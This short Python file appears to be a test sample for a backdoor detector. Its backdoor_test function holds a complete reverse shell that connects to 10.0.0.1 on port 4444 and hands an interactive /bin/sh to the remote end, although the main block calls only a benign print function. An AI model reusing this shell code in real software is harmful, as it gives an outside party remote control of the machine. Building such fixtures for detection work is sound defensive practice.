import os
import socket
import subprocess

def backdoor_test():
    # A reverse shell pattern to trigger backdoor detection
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("10.0.0.1", 4444))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    p = subprocess.call(["/bin/sh", "-i"])

def normal_function():
    print("This is benign code")

if __name__ == "__main__":
    normal_function()
